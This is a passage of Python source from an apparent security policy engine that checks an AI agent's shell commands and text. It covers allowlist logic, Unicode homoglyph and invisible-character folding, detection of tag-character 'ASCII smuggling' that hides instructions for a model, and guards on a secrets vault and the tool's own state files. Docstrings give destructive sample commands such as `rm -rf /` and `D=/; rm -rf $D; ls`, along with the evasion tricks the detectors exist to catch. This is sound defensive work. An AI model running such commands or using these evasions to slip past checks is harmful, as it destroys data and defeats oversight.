                            string_free = None if blanked is None else dict(_executable_lines(blanked)[0])
                        if string_free is not None and not any(
                            g.get("ruleId") == rule_id for g in self.evaluate(
                                {**synthetic, "command": string_free.get(lineno, ""),
                                 "_script_depth": _MAX_SCRIPT_DEPTH}, index, session_id, subject)
                        ):
                            continue
                    seen_rules.add(rule_key)
                    # Provenance: the match is in a script the command runs,
                    # not in the command text itself. A finding bubbling up
                    # from a nested script already carries its own (deeper)
                    # location — don't overwrite it with this level's.
                    if not f.get("viaScript"):
                        f["viaScript"] = rel
                        f["viaScriptLine"] = lineno
                        f["source"] = _SCRIPT_SOURCE
                        f["evidence"] = f"[{rel}:{lineno}] {f.get('evidence', '')}"
                        # Disambiguate ids when one command runs several
                        # scripts that trip the same rule (evaluate keys ids
                        # off `index`).
                        f["id"] = f"{f['id']}~s{n}{'i' * rule_key[1]}"
                    findings.append(f)

            # The pass above starts every line at the root. Follow the script's
            # own folder and its earlier cds too. Not needed for lines whose
            # scripts are past the depth limit anyway.
            if depth + 1 < _MAX_SCRIPT_DEPTH:
                moved, cut = _script_lines_elsewhere(lines, bases, str(root))
                again += [({**synthetic, "command": line}, text, where, seen_rules)
                          for line, text, where in moved]
                if cut:
                    findings.append(not_inspected(
                        rel, "the script changes directory too many times to follow", f"{n}d"))

        # Last, so these only use what is left of the script limit and never
        # push out a file the pass above reads.
        for k, (synthetic, text, where, seen_rules) in enumerate(again):
            for f in self._scan_invoked_script_contents(
                    synthetic, text, index, session_id, subject, depth + 1, seen, where):
                rule_key = (str(f.get("ruleId", "")), bool(f.get("contextInert")))
                if rule_key not in seen_rules:
                    seen_rules.add(rule_key)
                    f["id"] = f"{f['id']}~d{k}"
                    findings.append(f)
        return findings

    def _obfuscated_exec_finding(
        self,
        index: int,
        session_id: str,
        subject: Optional[Any],
        rel: str,
        lineno: int,
        snippet: str,
    ) -> Optional[Dict[str, Any]]:
        """Build the block finding for an obfuscated-exec site in an executed
        script, or in the typed command itself when ``rel`` is empty. Mode is
        resolved through the registered ``obfuscated-execution`` rule, so it
        honors the safety floor (remote_execution is core) and any
        explicit-selection waiver exactly as an inline finding would. Returns
        None if that rule is absent or disabled (a stripped-down policy)."""
        found = [r for r in [*self.rules, *self.parent_rules] if r.id == "obfuscated-execution"]
        rule = next((r for r in found if self._resolve_mode(r) == "enforce"), found[0] if found else None)
        if rule is None or not rule.enabled:
            return None
        finding_id = f"{rule.id}-{index}"
        return {
            "id": f"{session_id}:{finding_id}" if session_id else finding_id,
            "severity": rule.severity,
            "category": rule.category,
            "title": rule.title if rel else "Blocks a shell command that contains a NUL byte",
            "evidence": _truncate(f"[{rel}:{lineno}] obfuscated command execution: {snippet}" if rel else snippet),
            "eventIndex": index,
            "ruleId": rule.id,
            "action": rule.action,
            "subject": subject.as_dict() if subject is not None else None,
            "mode": self._resolve_mode(rule),
            "policyLayer": self.decision_layer(rule),
            **({"source": _SCRIPT_SOURCE, "viaScript": rel, "viaScriptLine": lineno} if rel else {}),
        }

    def check_command(self, command: str) -> List[Dict[str, Any]]:
        """Quick check: evaluate a shell command string. Returns findings."""
        event = {"type": "shell", "command": command}
        return self.evaluate(event, 0)

    def check_path(self, path: str, event_type: str = "file_read") -> List[Dict[str, Any]]:
        """Quick check: evaluate a file path. Returns findings."""
        event = {"type": event_type, "path": path}
        return self.evaluate(event, 0)

    def check_text(self, text: str, *, include_suppressed: bool = False) -> List[Dict[str, Any]]:
        """Quick check: evaluate arbitrary text (e.g. agent output) for
        PII / model-manipulation content and raw credentials. Returns findings."""
        event = {"type": "text", "content": text}
        findings = self.evaluate(event, 0, include_suppressed=include_suppressed)
        # No policy rule matches raw keys in text: the cloak's patterns live in
        # the bash hooks. Run the same patterns here, or a key passes as clean.
        from prismor.runtime.cloaking.patterns import find_credentials
        creds = find_credentials(text)
        if creds:
            findings.append({
                "ruleId": "credential-in-text", "severity": "HIGH", "category": "secret_access",
                "title": "Text contains a credential (matches a cloak detection pattern)",
                "evidence": ", ".join(creds[:5]), "action": "warn",
            })
        return findings

    def _is_allowlisted(self, rule_id: str, evidence: str) -> bool:
        return self.allowlist_match(rule_id, evidence) is not None

    def allowlist_match(
        self, rule_id: str, evidence: str,
        rule: Optional["CompiledRule"] = None, shell: bool = False,
        *, whole_call: bool = False, command: str = "",
    ) -> Optional["AllowlistEntry"]:
        """The allowlist entry suppressing this finding, or None.

        ``command`` is the shell command as it was typed. The evidence can hold
        more (the engine adds the inner command it unpacked), so an exception
        for the whole command has to be compared with this instead.

        Returning the entry rather than a bool is what lets a reader see *which*
        exception swallowed a match: a silently dropped finding is
        indistinguishable from a rule that never fired.
        """
        if rule is not None and rule.owner is not None and rule.owner is not self:
            return rule.owner.allowlist_match(rule_id, evidence, rule, shell, whole_call=whole_call)
        # Vetoes are resolved first and unconditionally: a veto that matches
        # means no allowlist may suppress this finding, whatever order the
        # entries appear in the merged policy. Without the two passes a
        # carve-out would silently depend on file ordering, and a later
        # project-level allowlist could out-rank an org-level veto.
        for entry in self.allowlists:
            if entry.type == "veto" and entry.applies_to(rule_id) and entry.patterns.search(evidence):
                return None
        for entry in self.allowlists:
            if entry.type != "allow" or not entry.applies_to(rule_id):
                continue
            # A local exception can't excuse a rule the org enforces. That takes
            # an org exemption, which the console grants and records.
            if ((entry.source in _LOCAL_LAYERS and rule_id in self._org_rule_ids)
                    or (entry.source == "project" and rule_id in self._project_locked_rule_ids)):
                continue
            # A `rule_ids: ["*"]` or match-anything entry blanks every floor and
            # self-protection finding. Those rules stay pinned; a named allow
            # for one rule still applies.
            if _floor_allowlist_rejected(rule_id, entry, rule):
                continue
            # A repo ships its own policy file, so on a floor rule it may only
            # excuse a complete statement (or a complete field), not a substring.
            covers = entry.covers
            if entry.source == "project" and _floor_rule(rule_id, rule):
                _literals = {(_literal_text(p) or "").lower() for p in entry.raw_patterns}
                covers = lambda text, _l=_literals: text.strip().lower() in _l  # noqa: E731
            if whole_call:
                # Tag exceptions cover the entire input, case-sensitively.
                # Neither substring nor individual shell-segment matches grant.
                if evidence and entry.match == "exact" and re.fullmatch(
                    _alternation(entry.raw_patterns), evidence,
                ):
                    return entry
                continue
            if rule is None or not shell:
                if covers == entry.covers:
                    if entry.patterns.search(evidence):
                        return entry
                    continue
                lines = evidence.splitlines() or [evidence]
                rest = "\n".join(ln for ln in lines if not covers(ln))
                if any(map(covers, lines)) and not (rest and rule is not None and _rule_hits(rule, rest)):
                    return entry
                continue
            # The whole command, spelled out and nothing else, so nothing can
            # ride along. Literal text only: a regex gets no new reach here.
            typed = command.strip()
            if entry.match == "exact" and typed and any(
                    _literal_text(p) == typed for p in entry.raw_patterns):
                return entry
            # Coverage is judged on the statements as written. The
            # normalized command also carries a basename spelling of each
            # (`/tmp/v/bin/pip install` -> `pip install`, for the rules); an
            # allow naming the full path could never cover that copy.
            raw = _strip_basename_copy(evidence)
            if covers(raw) and (entry.match == "exact" or covers != entry.covers):
                return entry
            # A shell command is allowed only if every statement the rule
            # still hits is itself covered: `<allowed>; <anything else>` used
            # to ride through on the allowed half's substring match.
            from prismor.runtime.data_boundary import _split_segments
            segments = [s.strip() for s in _split_segments(raw) if s.strip()]
            if not any(covers(s) for s in segments):
                continue
            residual = "\n".join(s for s in segments if not covers(s))
            # Variables the allowed part assigned are still set in the rest.
            held = _assigned_values(raw)
            rests = [residual, *_fill_literal_vars(residual, before=held)] if residual else []
            # The rule judges what is left in both spellings, as it did the call.
            if any(_rule_hits(rule, v) for r in rests for v in (r, _basename_command_words(r))):
                continue
            if residual and _floor_rule(rule_id, rule) and any(_rule_hits(rule, v) for v in _statement_spellings(
                    residual, not _local_jurisdiction(rule_id), held)):
                continue
            if rule_id in FACT_RULES and any(rule_id in rule_hits(r) for r in rests):
                continue
            return entry
        return None

    @property
    def egress_allowlist(self) -> List[str]:
        """The flat legacy allowlist (``settings.egress_allowlist``).

        Kept as a property because assigning it after construction is a
        supported way to configure an engine — ``scanner.py`` reads it, and
        callers/tests set it directly. Since the real screening now runs off the
        compiled :attr:`egress` policy, the setter has to rebuild that policy or
        a direct assignment would silently do nothing.
        """
        return self._egress_allowlist

    @egress_allowlist.setter
    def egress_allowlist(self, value: Any) -> None:
        self._egress_allowlist = list(value or [])
        # Only synthesize from the flat list when there is no richer policy to
        # clobber: a real settings.egress always wins over the legacy list.
        current = getattr(self, "egress", None)
        if current is None or current.legacy or not current.enabled:
            self.egress = EgressPolicy.from_settings(
                {"egress_allowlist": self._egress_allowlist},
                source=getattr(self, "_egress_source", "default"),
            )

    def _get_taint(self, session_id: str) -> Optional[Any]:
        """Return the taint store for this session, or None if unavailable.

        A caller-supplied ``taint_override`` wins outright: it means this
        evaluation has no local session file to read (hosted channel), so
        falling back to the disk store would silently lose the taint.
        """
        if self.taint_override is not None:
            return self.taint_override
        if not session_id or self.workspace is None:
            return None
        try:
            return _TaintStore(self.workspace, session_id)
        except Exception:
            return None


# ── Shared helpers ──────────────────────────────────────────────────────────

# Unicode scripts we treat as "latin-like" — mixing ASCII filenames with chars
# from other scripts (Cyrillic, Greek, Armenian, etc.) is a classic homoglyph
# attack vector. The check is conservative: it only fires on paths/commands
# that contain both ASCII letters AND non-ASCII-letter characters that look
# confusingly like ASCII letters.
_CONFUSABLE_CODEPOINTS = frozenset({
    # Cyrillic lookalikes: а в е к м н о р с т у х І ѕ і ј А В Е К М Н О Р С Т Х Ѵ
    0x0430, 0x0432, 0x0435, 0x043A, 0x043C, 0x043D, 0x043E,
    0x0440, 0x0441, 0x0442, 0x0443, 0x0445,
    0x0406, 0x0455, 0x0456, 0x0458,
    0x0410, 0x0412, 0x0415, 0x041A, 0x041C, 0x041D, 0x041E,
    0x0420, 0x0421, 0x0422, 0x0425, 0x0474,
    # Greek lookalikes: α β γ ε ζ η ι κ ν ο ρ υ χ Α Β Ε Ζ Η Ι Κ Μ Ν Ο Ρ Τ Υ Χ
    0x03B1, 0x03B2, 0x03B3, 0x03B5, 0x03B6, 0x03B7, 0x03B9, 0x03BA,
    0x03BD, 0x03BF, 0x03C1, 0x03C5, 0x03C7,
    0x0391, 0x0392, 0x0395, 0x0396, 0x0397, 0x0399, 0x039A, 0x039C,
    0x039D, 0x039F, 0x03A1, 0x03A4, 0x03A5, 0x03A7,
    # Latin-extended lookalikes (ı, ł, ɑ, etc.)
    0x0131, 0x0142, 0x0251, 0x0254, 0x0257, 0x0261, 0x0274, 0x0280,
    # Fullwidth letters (NFKC would normalise but we check pre-normalise)
    # (range U+FF21–U+FF3A / U+FF41–U+FF5A handled via range test)
    # Zero-width joiners & invisible separators — often abused
    0x200B, 0x200C, 0x200D, 0x2060, 0xFEFF,
})


_INVISIBLE_CODEPOINTS: frozenset = frozenset({
    0x200B,  # zero-width space
    0x200C,  # zero-width non-joiner
    0x200D,  # zero-width joiner
    0x2060,  # word joiner
    0xFEFF,  # BOM / zero-width no-break space
})


def _has_invisible_chars(text: str) -> bool:
    """Return True if ``text`` contains invisible zero-width characters.

    Unlike ``_has_suspicious_unicode``, this fires on invisible chars alone —
    no ASCII co-presence required. Used for skill content where zero-width
    characters have no legitimate purpose and indicate hidden payload injection.

    One legitimate use is tolerated: a joiner/non-joiner (U+200C/U+200D)
    between two non-ASCII characters (emoji ZWJ sequences,
    Indic and Persian scripts). A joiner touching ASCII is still flagged.
    """
    n = len(text)
    for i, ch in enumerate(text):
        cp = ord(ch)
        if 0xE0000 <= cp <= 0xE007F:
            return True
        if cp not in _INVISIBLE_CODEPOINTS:
            continue
        if cp in (0x200C, 0x200D) and 0 < i < n - 1 \
                and ord(text[i - 1]) > 0x7F and ord(text[i + 1]) > 0x7F \
                and ord(text[i + 1]) not in _INVISIBLE_CODEPOINTS:
            continue
        return True
    return False


def _has_suspicious_unicode(text: str) -> bool:
    """Return True if ``text`` contains known confusable or invisible
    characters that enable homoglyph bypass of ASCII-based detection rules.

    Conservative: ignores text that is purely non-ASCII (legitimate non-English
    filenames shouldn't false-positive) — only fires when ASCII letters and
    confusable non-ASCII letters appear in the same token.
    """
    if not text:
        return False
    has_ascii_letter = False
    has_confusable = False
    for i, ch in enumerate(text):
        cp = ord(ch)
        if cp < 0x80:
            if ch.isalpha():
                has_ascii_letter = True
            continue
        # Fullwidth Latin letters U+FF21–U+FF5A
        if 0xFF21 <= cp <= 0xFF5A:
            has_confusable = True
            continue
        if cp in (0x200C, 0x200D) and 0 < i < len(text) - 1 \
                and ord(text[i - 1]) > 0x7F and ord(text[i + 1]) > 0x7F:
            continue  # joins an emoji or Indic/Persian letters, as in _has_invisible_chars
        if cp in _CONFUSABLE_CODEPOINTS:
            has_confusable = True
            continue
    return has_ascii_letter and has_confusable


# Visual-confusable → ASCII folding table, used to re-scan text that evaded
# the literal-ASCII rule patterns. Mirrors _CONFUSABLE_CODEPOINTS above (that
# set answers "is this suspicious?"; this map answers "what did it imitate?").
# Only unambiguous visual lookalikes are mapped — a wrong entry would invent
# matches, so semantic equivalents that don't LOOK like their ASCII counterpart
# are deliberately omitted.
_CONFUSABLE_FOLD = {
    # Cyrillic lowercase
    0x0430: "a", 0x0432: "b", 0x0435: "e", 0x043A: "k", 0x043C: "m",
    0x043D: "h", 0x043E: "o", 0x0440: "p", 0x0441: "c", 0x0442: "t",
    0x0443: "y", 0x0445: "x", 0x0455: "s", 0x0456: "i", 0x0458: "j",
    # Cyrillic uppercase
    0x0410: "A", 0x0412: "B", 0x0415: "E", 0x041A: "K", 0x041C: "M",
    0x041D: "H", 0x041E: "O", 0x0420: "P", 0x0421: "C", 0x0422: "T",
    0x0425: "X", 0x0406: "I", 0x0474: "V",
    # Greek lowercase
    0x03B1: "a", 0x03B2: "b", 0x03B3: "y", 0x03B5: "e", 0x03B6: "z",
    0x03B7: "n", 0x03B9: "i", 0x03BA: "k", 0x03BD: "v", 0x03BF: "o",
    0x03C1: "p", 0x03C5: "u", 0x03C7: "x",
    # Greek uppercase
    0x0391: "A", 0x0392: "B", 0x0395: "E", 0x0396: "Z", 0x0397: "H",
    0x0399: "I", 0x039A: "K", 0x039C: "M", 0x039D: "N", 0x039F: "O",
    0x03A1: "P", 0x03A4: "T", 0x03A5: "Y", 0x03A7: "X",
    # Latin-extended lookalikes
    0x0131: "i", 0x0142: "l", 0x0251: "a", 0x0254: "o", 0x0257: "d",
    0x0261: "g", 0x0274: "n", 0x0280: "r",
    # Invisible / formatting characters — deleted outright. These are the
    # cheapest evasion (`r​m -rf /`) and have no legitimate use inside
    # a command, path, or injected instruction.
    0x200B: None, 0x200C: None, 0x200D: None, 0x200E: None, 0x200F: None,
    0x2060: None, 0x2061: None, 0x2062: None, 0x2063: None, 0x2064: None,
    0xFEFF: None, 0x00AD: None,
    # Bidi embedding/override controls (Trojan Source, CVE-2021-42574). These
    # reorder how a line RENDERS without changing the codepoint sequence the
    # model reads, so a directive can display as innocuous prose and still
    # match nothing until folded.
    0x202A: None,  # LRE
    0x202B: None,  # RLE
    0x202C: None,  # PDF
    0x202D: None,  # LRO
    0x202E: None,  # RLO
    # Bidi isolates — same trick, newer mechanism.
    0x2066: None,  # LRI
    0x2067: None,  # RLI
    0x2068: None,  # FSI
    0x2069: None,  # PDI
    # Line/paragraph separators fold to a real newline: patterns bounded by
    # [^\n] must see a line break here, or a payload split on U+2028 reads as
    # one long line and evades the bound.
    0x2028: "\n",  # LINE SEPARATOR
    0x2029: "\n",  # PARAGRAPH SEPARATOR
    # Invisible fillers that render as nothing despite living in text blocks.
    0x115F: None,  # HANGUL CHOSEONG FILLER
    0x1160: None,  # HANGUL JUNGSEONG FILLER
    0x180E: None,  # MONGOLIAN VOWEL SEPARATOR
}
# Unicode tag characters (U+E0000-E007F). Invisible when rendered, but models
# read U+E0041 as "A": "ASCII smuggling" hides a whole instruction in them.
# Fold each to the ASCII it shadows so the injection rules see the text.
_CONFUSABLE_FOLD.update({cp: chr(cp - 0xE0000) for cp in range(0xE0020, 0xE007F)})
_CONFUSABLE_FOLD.update({0xE0000: None, 0xE0001: None, 0xE007F: None})
# Variation selectors render as nothing on their own; a run of them can
# encode arbitrary bytes ("emoji smuggling"). Match-only text drops them.
_CONFUSABLE_FOLD.update({cp: None for cp in range(0xFE00, 0xFE10)})
_CONFUSABLE_FOLD.update({cp: None for cp in range(0xE0100, 0xE01F0)})

# Three or more tag characters in a row is hidden text, not a flag emoji
# modifier: subdivision flags put 3-6 tags right after U+1F3F4, and the
# lookbehind (U+1F3F4 or another tag) skips every start inside one. A payload
# behind U+1F3F4 escapes this finding but is still folded for the rules. Four or more
# variation selectors in a row never occur in real text.
_HIDDEN_TEXT_RE = re.compile(
    "(?<![\U0001F3F4\U000E0020-\U000E007E])[\U000E0020-\U000E007E]{3,}"
    "|[\uFE00-\uFE0F\U000E0100-\U000E01EF]{4,}"
)


def _hidden_unicode_text(text: str) -> Optional[str]:
    """Decoded preview of tag-character text hidden in ``text``, "" for a
    variation-selector run, or None when there is none."""
    if not text or max(text) < "\uFE00":
        return None
    m = _HIDDEN_TEXT_RE.search(text)
    if not m:
        return None
    run = m.group(0)
    if run[0] >= "\U000E0100" or run[0] <= "\uFE0F":
        return ""
    return "".join(chr(ord(c) - 0xE0000) for c in run)


def _fold_confusables(text: str) -> str:
    """Fold Unicode homoglyphs and invisible characters down to ASCII.

    NFKC first (collapses fullwidth forms, ligatures, and compatibility
    variants), then the visual-confusable table (which NFKC does not touch —
    Cyrillic 'е' and Latin 'e' are distinct characters, not compatibility
    variants of one another).

    Callers must treat the result as match-only text: it is not equivalent to
    the original and must never be shown as evidence or executed.
    """
    if not text:
        return text
    try:
        folded = unicodedata.normalize("NFKC", text)
    except Exception:
        folded = text
    return folded.translate(_CONFUSABLE_FOLD)


_ANSI_C_QUOTE_RE = re.compile(r"\$'((?:[^'\\]|\\.)*)'")
_SHELL_OPERATOR_CHARS = frozenset("();<>|&")


# ── Vault-guard context (issue #592) ────────────────────────────────────────
# The shell form of prismor-vault-access looks for the vault's directory name
# anywhere in a command. Test fixtures and docs routinely spell a FAKE home,
# e.g. `PRISMOR_SECRETS_DIR=/home/u/.prismor/secrets pytest`, which is not this
# user's vault. Such a mention is exempt only when every one of these holds,
# otherwise it still fires (fail closed):
#   * the whole path word is a literal absolute path: no `~`, `$`, globs,
#     braces, backslashes or backticks the shell could rewrite;
#   * after lexical normalisation (so `/home/u/../ubuntu` collapses) it is
#     `/home/<name>/.prismor/secrets[/...]` or `/Users/<name>/...`;
#   * that home is not the current user's ($HOME or the passwd entry), even
#     through a symlink, and its `.prismor` is not $PRISMOR_HOME;
#   * the path is not the live vault, and nothing exists there on disk -- a
#     real directory under another home is someone's actual vault.
_VAULT_DIRNAME = ".prismor/secrets"
# Characters that end a path word when scanning outwards from a mention.
_VAULT_WORD_DELIMS = frozenset(" \t\r\n\"'`;|&<>()=")
# Characters that let the shell turn the word into a different path.
_VAULT_UNSAFE_CHARS = frozenset("~$*?[]{}\\!`")
_FOREIGN_HOME_RE = re.compile(r"^/(?:home|Users)/[^/]+$")


def _current_homes() -> Set[str]:
    homes: Set[str] = set()
    try:
        homes.add(os.path.expanduser("~"))
    except Exception:
        pass
    try:
        import pwd
        homes.add(pwd.getpwuid(os.getuid()).pw_dir)
    except Exception:
        pass
    out: Set[str] = set()
    for h in homes:
        if h and h.startswith("/"):
            out.add(os.path.normpath(h))
            try:
                out.add(os.path.realpath(h))
            except Exception:
                pass
    return out


def _vault_word_bounds(cmd: str, start: int, end: int) -> Tuple[int, int]:
    """Expand ``cmd[start:end]`` outwards to the enclosing path word."""
    lo = start
    while lo > 0 and cmd[lo - 1] not in _VAULT_WORD_DELIMS:
        lo -= 1
    hi = end
    while hi < len(cmd) and cmd[hi] not in _VAULT_WORD_DELIMS:
        hi += 1
    return lo, hi


def _is_foreign_home_vault_mention(cmd: str, start: int, vault: str) -> bool:
    """True when the ``.prismor/secrets`` at ``cmd[start:]`` is a literal path
    under ANOTHER user's home that does not exist here. Anything uncertain
    returns False so the guard fires."""
    import posixpath

    end = start + len(_VAULT_DIRNAME)
    lo, hi = _vault_word_bounds(cmd, start, end)
    word = cmd[lo:hi]
    if not word.startswith("/") or any(c in _VAULT_UNSAFE_CHARS for c in word):
        return False
    # The home is whatever precedes the mention, normalised so `..`, `.` and
    # doubled slashes cannot disguise the real home.
    home = posixpath.normpath(cmd[lo:start] or "/")
    if not _FOREIGN_HOME_RE.match(home):
        return False
    foreign_vault = home + "/" + _VAULT_DIRNAME
    full = posixpath.normpath(word.rstrip("/") or "/")
    # The rest of the word must stay inside that foreign vault.
    if full != foreign_vault and not full.startswith(foreign_vault + "/"):
        return False
    try:
        real_homes = _current_homes()
        if home in real_homes or os.path.realpath(home) in real_homes:
            return False
        prismor_home = os.environ.get("PRISMOR_HOME")
        if prismor_home and posixpath.normpath(
                os.path.expanduser(prismor_home)) == home + "/.prismor":
            return False
        if vault:
            for candidate in (foreign_vault, os.path.realpath(foreign_vault)):
                if candidate == vault or candidate.startswith(vault + "/"):
                    return False
            real_vault = os.path.realpath(vault)
            real_cand = os.path.realpath(foreign_vault)
            if real_cand == real_vault or real_cand.startswith(real_vault + "/"):
                return False
        # Fixtures name homes that do not exist. A vault that really exists
        # under another home is somebody's secrets: keep guarding it.
        if os.path.lexists(foreign_vault) or os.path.lexists(home + "/.prismor"):
            return False
    except Exception:
        return False
    return True


def _shell_vault_mentions(cmd: str, vault: str) -> List[Tuple[int, int]]:
    """``(start, end)`` of every mention in ``cmd`` the vault guard acts on.

    The default directory name matches every expansion form of the default
    location (``~/``, ``$HOME/``, absolute, relative); ``vault`` matches a
    custom ``PRISMOR_SECRETS_DIR``. A default-name mention that sits under
    another user's home (a test fixture) is dropped, see
    _is_foreign_home_vault_mention.
    """
    hits: List[Tuple[int, int]] = []
    i = cmd.find(_VAULT_DIRNAME)
    while i != -1:
        if not _is_foreign_home_vault_mention(cmd, i, vault):
            hits.append((i, i + len(_VAULT_DIRNAME)))
        i = cmd.find(_VAULT_DIRNAME, i + 1)
    if vault:
        i = cmd.find(vault)
        while i != -1:
            hits.append((i, i + len(vault)))
            i = cmd.find(vault, i + 1)
    return hits


_DECLOAK_UNWRAP_FAILED_TITLE = "Prismor could not unwrap its own cloak wrapper"
_DECLOAK_UNWRAP_FAILED_GUIDANCE = (
    "Prismor's cloak hook wraps Bash calls in an output scrubber that names "
    "the vault folder. This wrapper did not parse back, so Prismor could not "
    "judge the command on its own and blocked it to be safe. Update Prismor; "
    "if it persists, report this session id."
)


def _only_in_decloak_tail(cmd: str, spans: List[Tuple[int, int]]) -> bool:
    """True when every vault mention sits in decloak.sh's scrubber tail.

    unwrap_decloak runs before policy, so a command that still ends in that
    tail is one it could not take apart (e.g. mangled quoting, #1041).
    """
    try:
        from prismor.runtime.cloaking.runtime import _DECLOAK_TAIL_RE
    except Exception:
        return False
    m = _DECLOAK_TAIL_RE.search(cmd)
    return bool(m) and all(start >= m.start() for start, _ in spans)


def _evidence_around(text: str, start: int, end: int, width: int = 220) -> str:
    """``width`` characters of ``text`` centred on ``text[start:end]``."""
    text = str(text)
    if len(text) <= width:
        return text.strip()
    lo = max(0, min(start - (width - (end - start)) // 2, len(text) - width))
    hi = lo + width
    return ("..." if lo else "") + text[lo:hi] + ("..." if hi < len(text) else "")


# A heredoc operator and its delimiter, in any form bash takes (`<<\\EOF`,
# `<<'E-F'`); not `<<<`, whose word is re-spelled like any other.
_HEREDOC_OPEN_RE = re.compile(
    r"""(?<![<\\])<<(?!<)-?[ \t]*(?:'[^'\n]*'|"[^"\n]*"|\\?[^\s<>|&;]+)""")


def _dequote_shell(cmd: str) -> Optional[str]:
    """Re-spell a shell command the way the shell will see each word.

    Quote removal and backslash escapes go through ``shlex``; ``$'...'``
    (ANSI-C quoting, which shlex does not know) is decoded first. Words come
    back re-quoted with ``shlex.quote`` and operators stay bare, so
    ``echo 'chmod 777'; r''m -rf /`` becomes ``echo 'chmod 777' ; rm -rf /``
    and the context check can still tell the echo argument from the command.

    Works line by line. A heredoc operator and its delimiter are kept as
    written, so the body still reads as data to the context check; the rest
    of the opening line (redirect targets, a second command) is re-spelled,
    so ``cat <<'EOF' >x'y'`` reaches the rules as ``> xy``. A part that does
    not parse (a quote spanning lines) is kept as it is.

    Match-only text, like ``_fold_confusables``. Returns None when nothing
    changes.
    """
    if not cmd or not any(c in cmd for c in "'\"\\"):
        return None

    def respell(text: str) -> str:
        try:
            text = _ANSI_C_QUOTE_RE.sub(
                lambda m: shlex.quote(
                    m.group(1).encode("latin-1", "backslashreplace").decode("unicode_escape")
                ),
                text,
            )
            lexer = shlex.shlex(text, posix=True, punctuation_chars=True)
            lexer.whitespace_split = True
            lexer.commenters = ""
            return " ".join(
                w if set(w) <= _SHELL_OPERATOR_CHARS else shlex.quote(w)
                for w in lexer
            )
        except (ValueError, UnicodeError):
            return text

    out = []
    for line in cmd.split("\n"):
        parts, pos = [], 0
        for heredoc in _HEREDOC_OPEN_RE.finditer(line):
            parts += [respell(line[pos:heredoc.start()]), heredoc.group(0)]
            pos = heredoc.end()
        parts.append(respell(line[pos:]))
        out.append(" ".join(p for p in parts if p))
    dequoted = "\n".join(out)
    if " ".join(dequoted.split()) == " ".join(cmd.split()):
        return None
    return dequoted


# Windows spellings (issue 1116). PowerShell escapes with a backtick and cmd
# with a caret, so a backtick or caret inside a file name still names it;
# joined string literals ("un" + "lock...") too. A Windows path keeps
# backslashes as separators, which the POSIX rewrite above eats as escapes,
# so rules anchored on `/` never see it. A wildcard or 8.3 short name
# (UNLOCK~1.JSO) under the Prismor home names one of its state files.
_WIN_JOIN_RE = re.compile(r"""(['"])\s*\+\s*(['"])""")
_WIN_ESCAPE_RE = re.compile(r"(?<=[\w.\\/-])[`^](?=[\w.-])")
_WIN_TOKEN_RE = re.compile(r"""[^\s'"();|&<>,]+""")
_WIN_PATH_RE = re.compile(r"(?i)(?:[a-z]:\\|\$env:\w+\\|\$home\\|%\w+%\\|~\\|\.{1,2}\\|\\\\)|\\\.prismor\\")
_PRISMOR_DIR_RE = re.compile(r"(?i)\.prismor|prismo~\d+")
# ponytail: the state files prismor-self-edit guards, most sensitive first
# (spelled from stems so this source never names them). A wildcard must start
# with a letter: `*` or `*.json` alone stays unresolved, and so does a
# relative name after a `cd` into the home.
_PRISMOR_STATE_FILES = tuple(f"{stem}.json" for stem in (
    "unlock", "unlock-grant", "pause", "floor-off", "identity",
    "allow-rules-off", "allow-rules-added", "approvals", "telemetry_chain")) + tuple(
    f"{stem}.key" for stem in ("pause", "hookd")) + ("receipt_signing_key",)


def _resolve_state_glob(token: str) -> str:
    import fnmatch
    head, sep, base = token.rpartition("/")
    if not sep or not _PRISMOR_DIR_RE.fullmatch(head.rsplit("/", 1)[-1]) or not base[:1].isalpha():
        return token
    short = re.fullmatch(r"(?i)([a-z0-9_-]+)~\d+(\.\w{1,3})?", base)
    if short:
        glob = short.group(1) + "*" + (short.group(2) + "*" if short.group(2) else "")
    elif any(c in base for c in "*?["):
        glob = base
    else:
        return token
    name = next((n for n in _PRISMOR_STATE_FILES if fnmatch.fnmatchcase(n, glob.lower())), None)
    return f"{head}/{name}" if name else token


def _respell_windows(cmd: str) -> Optional[str]:
    """``cmd`` the way PowerShell or cmd reads it, for matching only; None
    when that changes nothing. Additive to the raw and POSIX spellings."""
    if not cmd or not any(c in cmd for c in "`^\\+*?~"):
        return None
    # Joined literals only alongside a Windows path: a Python URL built from
    # parts ('http://localhost' + '/api/' + ...) is judged as written.
    text = _WIN_JOIN_RE.sub("", cmd) if _WIN_PATH_RE.search(cmd) else cmd
    text = _WIN_ESCAPE_RE.sub("", text)

    def token(m: "re.Match[str]") -> str:
        t = m.group(0)
        if "\\" in t and _WIN_PATH_RE.search(t):
            t = t.replace("\\", "/")
        return _resolve_state_glob(t) if "/" in t else t

    text = _WIN_TOKEN_RE.sub(token, text)
    return text if text != cmd else None


_HEREDOC_START_RE = re.compile(r"<<-?[ \t]*['\"]?(\w+)['\"]?")


# A `python -c` string still open at the end of its line.
_OPEN_PY_PROGRAM_RE = re.compile(
    r"""python[23]?\s+-c\s+(?:"[^"\n]*|'[^'\n]*)\n""", re.IGNORECASE)
# The whole shell word after `python -c`, quoted pieces and bare ones.
_PY_PROGRAM_RE = re.compile(
    r"""(python[23]?\s+-c\s+)((?:"(?:[^"\\]|\\.)*"|'[^']*'|\\.|[^\s"'\\;&|<>()])+)""", re.IGNORECASE | re.DOTALL)


def _join_py_programs(cmd: str) -> str:
    """Spell each multi-line ``python -c`` program as Python gets it, on one
    line in one pair of ``"`` with only ``'`` inside, so a pattern reads all of
    it. It is found by its own quotes: an odd quote elsewhere cannot hide it."""
    def _one_line(m: "re.Match[str]") -> str:
        if "\n" not in m.group(2):
            return m.group(0)
        try:
            program = "".join(shlex.split(m.group(2)))
        except ValueError:
            program = m.group(2)
        return m.group(1) + '"' + program.replace('"', "'").replace("\n", " ") + '"'
    return _PY_PROGRAM_RE.sub(_one_line, cmd)


def _dequoted_hit(patterns: "re.Pattern[str]", dequoted: str, raw: str) -> bool:
    """``patterns`` matches the dequoted text of the command ``raw``.

    ``_dequote_shell`` works line by line, so it strips the Python quotes in a
    multi-line ``python -c`` program, and a package probe no longer reads as
    one. A match that runs from ``python -c "`` into those lines is judged
    again on the program as Python gets it. A match inside the lines counts."""
    pos, respell = 0, False
    while (m := patterns.search(dequoted, pos)) is not None:
        head = _OPEN_PY_PROGRAM_RE.match(dequoted, m.start())
        if head is None or m.end() <= head.end():
            return True
        pos, respell = head.end(), True
    return respell and patterns.search(_join_py_programs(raw)) is not None


def _filled_statements(command: str, remote: bool, assigned_in: str = "") -> List[str]:
    """The simple commands of ``command`` (shell_context.statements), as written
    and with its own variables filled in: ``D=/; rm -rf $D; ls`` runs ``rm -rf /``."""
